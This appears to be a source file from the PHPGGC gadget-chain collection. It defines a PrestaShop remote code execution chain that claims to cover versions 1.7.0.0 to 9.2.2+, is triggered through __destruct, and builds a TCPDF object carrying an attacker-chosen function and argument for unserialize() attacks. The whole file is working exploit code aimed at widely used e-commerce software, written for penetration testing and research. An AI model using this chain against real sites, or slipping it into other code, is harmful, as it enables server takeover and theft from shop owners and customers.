<?php

namespace GadgetChain\PrestaShop;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '1.7.0.0 <= 9.2.2+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The function receives a second argument, a string passed by reference.';

    public function generate(array $parameters)
    {
        return new \TCPDF(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
